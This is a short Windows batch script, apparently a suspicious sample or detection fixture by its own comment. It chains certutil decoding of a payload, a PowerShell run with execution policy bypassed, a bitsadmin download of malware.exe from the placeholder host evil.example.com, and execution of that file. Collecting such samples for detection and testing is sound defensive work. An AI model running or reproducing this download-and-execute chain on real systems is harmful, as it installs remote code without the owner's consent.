@echo off
REM Suspicious batch - download and execute PowerShell
certutil -decode payload.txt C:\Temp\payload.exe
powershell.exe -ExecutionPolicy Bypass -File C:\Temp\payload.ps1
bitsadmin /transfer "downloadJob" http://evil.example.com/malware.exe C:\Temp\malware.exe
start C:\Temp\malware.exe
